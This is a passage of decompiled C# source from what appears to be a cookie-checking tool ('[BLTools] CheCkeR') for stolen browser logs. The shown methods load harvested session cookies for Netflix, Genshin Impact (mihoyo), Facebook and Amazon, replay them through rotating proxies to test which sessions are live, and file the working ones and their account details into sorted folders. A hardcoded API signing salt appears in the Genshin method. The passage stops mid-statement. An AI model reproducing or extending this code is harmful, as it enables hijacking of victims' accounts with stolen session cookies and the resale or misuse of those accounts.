									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Standart.txt", string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											email,
											" | Plan: ",
											premium,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (MainWindow.netflix_sfl)
										{
											Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\Standart.txt", string.Concat(new string[]
											{
												link,
												"\r\nEmail: ",
												email,
												" | Plan: ",
												premium,
												"\r\n---------------------------\r\n",
												text,
												"---------------------------\r\n\r\n"
											}));
											Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\cookies.txt", text);
										}
										Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text8,
											"\\[Standart - ",
											premium,
											"] [",
											email,
											"].txt"
										}), text);
									}
								}
								else if (premium == "No Streaming Plan")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoPlan.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										" | Plan: ",
										premium,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Other.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										" | Plan: ",
										premium,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.netflixCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403") || ex.Status.ToString().Contains("Status code: 404") || ex.Status.ToString().Contains("Status code: 400") || ex.Status.ToString().Contains("Status code: 404") || ex.Status.ToString().Contains("Status code: 400") || ex.Status.ToString().Contains("Status code: 301") || ex.Status.ToString().Contains("Status code: 302"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000027 RID: 39 RVA: 0x0001A1C4 File Offset: 0x000183C4
		private string GenshinChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("mihoyo.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.genshin_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("ltoken") || !httpRequest.Cookies.ContainsKey("ltuid"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("Accept", "*/*");
						httpRequest.AddHeader("x-rpc-app_version", "1.5.0");
						httpRequest.AddHeader("x-rpc-client_type", "5");
						httpRequest.AddHeader("x-rpc-language", "en");
						string text3 = MainWindow.Pars(httpRequest.Cookies.ToString(), "ltuid=", ";", 0);
						string text4 = httpRequest.Get("https://bbs-api-os.mihoyo.com/game_record/card/wapi/getGameRecordCard?uid=" + text3, null).ToString();
						if (text4.Contains("\"retcode\":0,"))
						{
							string text5 = this.resfold + "\\Genshin";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5);
							}
							if (text4.Contains("\"list\":[]"))
							{
								Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Empty.txt", string.Concat(new string[]
								{
									link,
									"\r\nUID: ",
									text3,
									"\r\n---------------------------\r\n",
									text,
									"---------------------------\r\n\r\n"
								}));
							}
							else
							{
								string text6 = MainWindow.Pars(text4, "\"game_role_id\":\"", "\"", 0);
								string text7 = MainWindow.Pars(text4, "\"nickname\":\"", "\"", 0);
								string lvl = MainWindow.Pars(text4, "\"level\":", ",", 0);
								string region = MainWindow.Pars(text4, "\"region\":\"", "\"", 0);
								string str = MainWindow.Pars(text4, "\"data\":[", "]", 0);
								string[] array4 = str.Substrings("\"value\":\"", "\"", StringComparison.Ordinal);
								string achievements = string.Empty;
								string active = string.Empty;
								string characters = string.Empty;
								string spyral = string.Empty;
								if (array4.Length != 0)
								{
									achievements = array4[2];
									active = array4[0];
									characters = array4[1];
									spyral = array4[3];
								}
								else
								{
									achievements = "0";
									active = "0";
									characters = "0";
									spyral = "0";
								}
								long num3 = DateTimeOffset.UtcNow.ToUnixTimeSeconds();
								string text8 = MainWindow.RndStr(6);
								string text9 = MainWindow.CreateMD5("salt=6s25p5ox5y14umn1p61aqyyvbvvl3lrt&t=" + num3.ToString() + "&r=" + text8);
								httpRequest.AddHeader("x-rpc-app_version", "1.5.0");
								httpRequest.AddHeader("x-rpc-client_type", "5");
								httpRequest.AddHeader("x-rpc-language", "en");
								httpRequest.AddHeader("DS", string.Concat(new string[]
								{
									num3.ToString(),
									",",
									text8,
									",",
									text9
								}));
								text4 = httpRequest.Get("https://bbs-api-os.mihoyo.com/game_record/genshin/api/index?server=" + region + "&role_id=" + text6, null).ToString();
								if (text4.Contains("\"retcode\":0,"))
								{
									string str2 = MainWindow.Pars(text4, "\"avatars\":[", "]", 0);
									string[] value = str2.Substrings("\"id\":", ",", StringComparison.Ordinal);
									string text10 = string.Join(",", value);
									num3 = DateTimeOffset.UtcNow.ToUnixTimeSeconds();
									text8 = MainWindow.RndStr(6);
									text9 = MainWindow.CreateMD5("salt=6s25p5ox5y14umn1p61aqyyvbvvl3lrt&t=" + num3.ToString() + "&r=" + text8);
									httpRequest.AddHeader("x-rpc-app_version", "1.5.0");
									httpRequest.AddHeader("x-rpc-client_type", "5");
									httpRequest.AddHeader("x-rpc-language", "en");
									httpRequest.AddHeader("DS", string.Concat(new string[]
									{
										num3.ToString(),
										",",
										text8,
										",",
										text9
									}));
									text4 = httpRequest.Post("https://bbs-api-os.mihoyo.com/game_record/genshin/api/character", string.Concat(new string[]
									{
										"{\"character_ids\":[",
										text10,
										"],\"role_id\":\"",
										text6,
										"\",\"server\":\"",
										region,
										"\"}"
									}), "application/json;charset=utf-8").ToString();
									string text11 = string.Empty;
									if (text4.Contains("\"retcode\":0,"))
									{
										string[] array5 = text4.Substrings("\"image\":\"https://upload-os-bbs.mihoyo.com/game_record/genshin/character_image/UI_AvatarIcon", "\"costumes\":", StringComparison.Ordinal);
										if (array5.Length != 0)
										{
											for (int i = 0; i < array5.Length; i++)
											{
												string strSource = MainWindow.Pars(array5[i], "\"weapon\":{", "\"desc\":\"", 0);
												string text12 = MainWindow.Pars(array5[i], "\"rarity\":", ",", 0);
												if (text12 == "105")
												{
													text12 = "5";
												}
												if (text12 == "104")
												{
													text12 = "4";
												}
												if (text12 == "103")
												{
													text12 = "3";
												}
												if (text12 == "102")
												{
													text12 = "2";
												}
												if (text12 == "101")
												{
													text12 = "1";
												}
												text11 = string.Concat(new string[]
												{
													text11,
													"\t",
													text12,
													"* ",
													MainWindow.Pars(array5[i], "\"icon\":\"https://upload-os-bbs.mihoyo.com/game_record/genshin/character_icon/UI_AvatarIcon_", ".png\"", 0),
													" | LVL: ",
													MainWindow.Pars(array5[i], "\"level\":", ",", 0),
													" | Fetter: ",
													MainWindow.Pars(array5[i], "\"fetter\":", ",", 0),
													" | Constellations: ",
													MainWindow.Pars(array5[i], "\"actived_constellation_num\":", ",", 0),
													"\r\n\t\tWeapon: ",
													MainWindow.Pars(strSource, "\"rarity\":", ",", 0),
													"* ",
													MainWindow.Pars(strSource, "\"icon\":\"https://upload-os-bbs.mihoyo.com/game_record/genshin/equip/UI_EquipIcon_", ".png\"", 0),
													" | LVL: ",
													MainWindow.Pars(strSource, "\"level\":", ",", 0),
													"\r\n"
												});
											}
										}
										else
										{
											text11 = "Not Found Characters\r\n";
										}
									}
									else
									{
										text11 = "Not Found Characters\r\n";
									}
									if (MainWindow.genshin_sfl && Convert.ToInt32(characters) > 0)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\[BLTools] Full Logs\\[",
											characters,
											" ch] [",
											achievements,
											" achi] [",
											lvl,
											" lvl] ",
											folder
										}));
										string text13 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\[BLTools] Full Logs\\[",
											characters,
											" ch] [",
											achievements,
											" achi] [",
											lvl,
											" lvl] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text13))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text13);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text13,
											"\\[",
											characters,
											" characters] [",
											achievements,
											" achievements] [",
											lvl,
											" lvl] [",
											text3,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nUID: ",
											text3,
											" - ",
											text7,
											" | Characters: ",
											characters,
											" | LVL: ",
											lvl,
											" | Achievements: ",
											achievements,
											" | ActiveDays: ",
											active,
											" | Spiral abyss: ",
											spyral,
											" | Region: ",
											region,
											"\r\n-----Characters-----\r\n",
											text11,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text13 + "\\cookies_" + text3 + ".txt", text);
									}
									string text14 = this.resfold + "\\Genshin Cookies";
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text14))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text14);
									}
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text14,
										"\\[",
										characters,
										" characters] [",
										achievements,
										" achievements] [",
										lvl,
										" lvl] [",
										text3,
										"].txt"
									}), text);
									if (Convert.ToInt32(characters) > 0)
									{
										base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
										{
											System.Windows.Controls.TextBox textBox = this.textBox11;
											textBox.Text = string.Concat(new string[]
											{
												textBox.Text,
												"[Genshin] : Characters: ",
												characters,
												" | LVL: ",
												lvl,
												" | Achievements: ",
												achievements,
												" | ActiveDays: ",
												active,
												" | Spiral abyss: ",
												spyral,
												" | Region: ",
												region,
												"\r\n"
											});
										}), Array.Empty<object>());
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Characters.txt", string.Concat(new string[]
										{
											link,
											"\r\nUID: ",
											text3,
											" - ",
											text7,
											" | Characters: ",
											characters,
											" | LVL: ",
											lvl,
											" | Achievements: ",
											achievements,
											" | ActiveDays: ",
											active,
											" | Spiral abyss: ",
											spyral,
											" | Region: ",
											region,
											"\r\n-----Characters-----\r\n",
											text11,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5 + "\\Characters\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5 + "\\Characters\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\Characters\\[",
											characters,
											" characters] [",
											achievements,
											" achievements] [",
											lvl,
											" lvl] [",
											text3,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nUID: ",
											text3,
											" - ",
											text7,
											" | Characters: ",
											characters,
											" | LVL: ",
											lvl,
											" | Achievements: ",
											achievements,
											" | ActiveDays: ",
											active,
											" | Spiral abyss: ",
											spyral,
											" | Region: ",
											region,
											"\r\n-----Characters-----\r\n",
											text11,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									else
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\NoCharacters.txt", string.Concat(new string[]
										{
											link,
											"\r\nUID: ",
											text3,
											" - ",
											text7,
											" | Characters: ",
											characters,
											" | LVL: ",
											lvl,
											" | Achievements: ",
											achievements,
											" | ActiveDays: ",
											active,
											" | Spiral abyss: ",
											spyral,
											" | Region: ",
											region,
											"\r\n-----Characters-----\r\n",
											text11,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (Convert.ToInt32(achievements) > 0)
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Achievements.txt", string.Concat(new string[]
										{
											link,
											"\r\nUID: ",
											text3,
											" - ",
											text7,
											" | Characters: ",
											characters,
											" | LVL: ",
											lvl,
											" | Achievements: ",
											achievements,
											" | ActiveDays: ",
											active,
											" | Spiral abyss: ",
											spyral,
											" | Region: ",
											region,
											"\r\n-----Characters-----\r\n",
											text11,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (Convert.ToInt32(lvl) > 0)
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\LVL.txt", string.Concat(new string[]
										{
											link,
											"\r\nUID: ",
											text3,
											" - ",
											text7,
											" | Characters: ",
											characters,
											" | LVL: ",
											lvl,
											" | Achievements: ",
											achievements,
											" | ActiveDays: ",
											active,
											" | Spiral abyss: ",
											spyral,
											" | Region: ",
											region,
											"\r\n-----Characters-----\r\n",
											text11,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5 + "\\LVL\\"))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5 + "\\LVL\\");
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\LVL\\[",
											lvl,
											" lvl] [",
											characters,
											" characters] [",
											achievements,
											" achievements] [",
											text3,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nUID: ",
											text3,
											" - ",
											text7,
											" | Characters: ",
											characters,
											" | LVL: ",
											lvl,
											" | Achievements: ",
											achievements,
											" | ActiveDays: ",
											active,
											" | Spiral abyss: ",
											spyral,
											" | Region: ",
											region,
											"\r\n-----Characters-----\r\n",
											text11,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
								}
							}
							this.valideCounter++;
							this.cookiesCounter++;
							this.genshinCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000028 RID: 40 RVA: 0x0001B8A0 File Offset: 0x00019AA0
		private string FacebookChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						string text2 = string.Empty;
						if (this.soft)
						{
							foreach (string text3 in source.Distinct<string>())
							{
								try
								{
									if (text3.Contains("\t") && text3.Contains(".") && text3.Contains("/") && text3.Split(new char[]
									{
										'\t'
									})[0].Contains("facebook.com") && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
									{
										'\t'
									})[5]))
									{
										if (text3.Split(new char[]
										{
											'\t'
										})[5] == "c_user")
										{
											text2 = text3.Split(new char[]
											{
												'\t'
											})[6];
										}
										httpRequest.Cookies.Add(text3.Split(new char[]
										{
											'\t'
										})[5], text3.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.fb_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text3.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text3.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("c_user") || !httpRequest.Cookies.ContainsKey("xs"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						httpRequest.AddHeader("Upgrade-Insecure-Requests", "1");
						httpRequest.AddHeader("DNT", "1");
						string text4 = httpRequest.Get("https://www.facebook.com/friends/list", null).ToString();
						if (text4.Contains("\"actorID\":\"" + text2 + "\""))
						{
							string text5 = this.resfold + "\\Facebook";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5);
							}
							if (this.soft && MainWindow.fb_sfl)
							{
								this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text5,
									"\\[BLTools] Full Logs\\",
									folder
								}));
								string text6 = string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text5,
									"\\[BLTools] Full Logs\\",
									folder,
									"\\[BLTools] CheCkeR"
								});
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text6))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text6);
								}
								Alphaleonis.Win32.Filesystem.File.AppendAllText(text6 + "\\" + text2 + ".txt", string.Concat(new string[]
								{
									link,
									"\r\nProfile: https://www.facebook.com/",
									text2,
									"\r\n---------------------------\r\n",
									text,
									"---------------------------\r\n\r\n"
								}));
								Alphaleonis.Win32.Filesystem.File.AppendAllText(text6 + "\\cookies_" + text2 + ".txt", text);
							}
							Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\AllValideSession.txt", string.Concat(new string[]
							{
								link,
								"\r\nProfile: https://www.facebook.com/",
								text2,
								"\r\n---------------------------\r\n",
								text,
								"---------------------------\r\n\r\n"
							}));
							string text7 = this.resfold + "\\Facebook Cookies";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7);
							}
							Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
							{
								this.PathToFolder,
								"\\",
								text7,
								"\\cookies [",
								text2,
								"].txt"
							}), text);
							this.valideCounter++;
							this.cookiesCounter++;
							this.facebookCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000029 RID: 41 RVA: 0x0001C1E8 File Offset: 0x0001A3E8
		private string AmazonChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						MainWindow.<>c__DisplayClass174_0 CS$<>8__locals1 = new MainWindow.<>c__DisplayClass174_0();
						CS$<>8__locals1.<>4__this = this;
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						CS$<>8__locals1.country = string.Empty;
						string text2 = string.Empty;
						if (this.soft)
						{
							foreach (string text3 in source.Distinct<string>())
							{
								if (text3.Contains("\t") && text3.Contains(".") && text3.Contains("/"))
								{
									try
									{
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.com" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.com" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-main") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-main") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-main")))
											{
												if (!text2.Contains("US"))
												{
													text2 += "US ";
												}
												CS$<>8__locals1.country = "US";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num2 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num2.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
